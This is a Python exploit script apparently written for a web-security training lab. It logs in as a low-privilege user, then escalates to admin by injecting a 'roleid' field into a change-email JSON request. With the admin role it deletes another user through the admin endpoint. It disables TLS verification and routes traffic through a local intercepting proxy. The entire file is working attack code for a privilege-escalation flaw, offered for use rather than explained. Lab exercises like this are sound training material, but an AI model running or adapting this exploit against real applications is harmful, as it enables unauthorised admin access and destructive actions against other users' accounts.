import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def access_control(s,url):
	data={'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		json={'email':'ara@ara.com','roleid':2}
		res=s.post(url+'/my-account/change-email',json=json,verify=False,proxies=proxies)
		if 'Admin' in res.text:
			response=s.get(url+'/admin/delete?username=carlos',verify=False,proxies=proxies)
			if "200"  in str(response.status_code):
				print("[+] Successfully deleted user Carlos")
			else:
				print("[-] Not successful exploit")
		else:
			print("[-] Could not delete user carlos")
			sys.exit(-1)
	else:
		print("[-] Failed to login")
		sys.exit(-1)
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	access_control(s,url)

